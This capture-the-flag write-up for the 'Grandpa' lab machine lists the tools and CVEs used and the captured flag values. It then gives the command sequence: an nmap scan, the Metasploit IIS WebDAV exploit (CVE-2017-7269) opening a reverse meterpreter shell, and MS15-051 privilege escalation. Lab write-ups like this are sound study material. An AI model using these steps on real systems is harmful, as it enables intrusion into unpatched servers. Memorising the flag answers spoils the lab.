# Grandpa Machine
![alt text](assets/grandpa.png)

## Tools
- Nmap 
- Metasploit

# Vuln 
- CVE-2017-7269
- CVE-2015-1701

# Flags 
- User Flag: bdff5ec67c3cff017f2bedc146a5d869
- Root Flag: 9359e905a2c35f861f6a57cecf28bb7b

# Practice
## Scanning
<pre>
$ nmap -A 10.10.10.14 -v 
</pre>
![alt text](assets/image.png)

- Microsoft IIS httpd 6.0 => CVE-2017-7269

Reference: https://nvd.nist.gov/vuln/detail/cve-2017-7269

## Attack
### Start
<pre>
$ msfconsole
$ search CVE-2017-7269
</pre>
### Exploit
<pre>
$ use exploit/windows/iis/iis_webdav_scstoragepathfromurl
$ set LHOST 10.10.14.27
$ set RHOST 10.10.10.14
$ run
</pre>
### Privilege escalation
<pre>
meterpreter > ps
meterpreter > migrate 3908
</pre>
![alt text](assets/image-1.png)
<pre>
$ use post/multi/recon/local_exploit_suggester 
$ set session 1
$ run
</pre>
![alt text](assets/image-2.png)
<pre>
$ use exploit/windows/local/ms15_051_client_copy_image
$ set LHOST 10.10.14.27
$ set LPORT 4445
$ run
</pre>
![alt text](assets/image-3.png)
# Find Flags
- User Flag: C:\Documents and Settings\Harry\Desktop\user.txt 
- Root FLag: C:\Documents and Settings\Administrator\Desktop\root.txt

